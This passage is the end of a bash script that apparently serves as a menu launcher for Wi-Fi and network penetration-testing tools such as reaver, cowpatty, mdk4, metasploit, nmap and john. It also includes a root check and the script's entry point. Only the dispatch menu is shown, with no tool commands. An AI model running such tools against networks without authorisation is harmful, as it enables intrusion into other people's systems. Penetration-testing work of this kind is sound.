            12) run_reaver ;;
            13) run_bully ;;
            14) run_cowpatty ;;
            15) run_mdk4 ;;
            16) run_fern ;;
            17) run_metasploit ;;
            18) run_nmap ;;
            19) run_netdiscover ;;
            20) run_wireshark ;;
            21) run_john ;;
            22) run_airmon ;;
            [qQ]) echo -e "\n${GREEN}Exiting. Stay ethical.${RESET}\n"; exit 0 ;;
            *) echo -e "${RED}Invalid option.${RESET}"; sleep 1 ;;
        esac

        echo ""
        read -rp "$(echo -e ${YELLOW}"Press Enter to return to menu...${RESET}")"
    done
}

# ═══════════════════════════════════════════════════════════════
# ENTRY POINT
# ═══════════════════════════════════════════════════════════════

check_root
detect_pkg_manager
main_menu
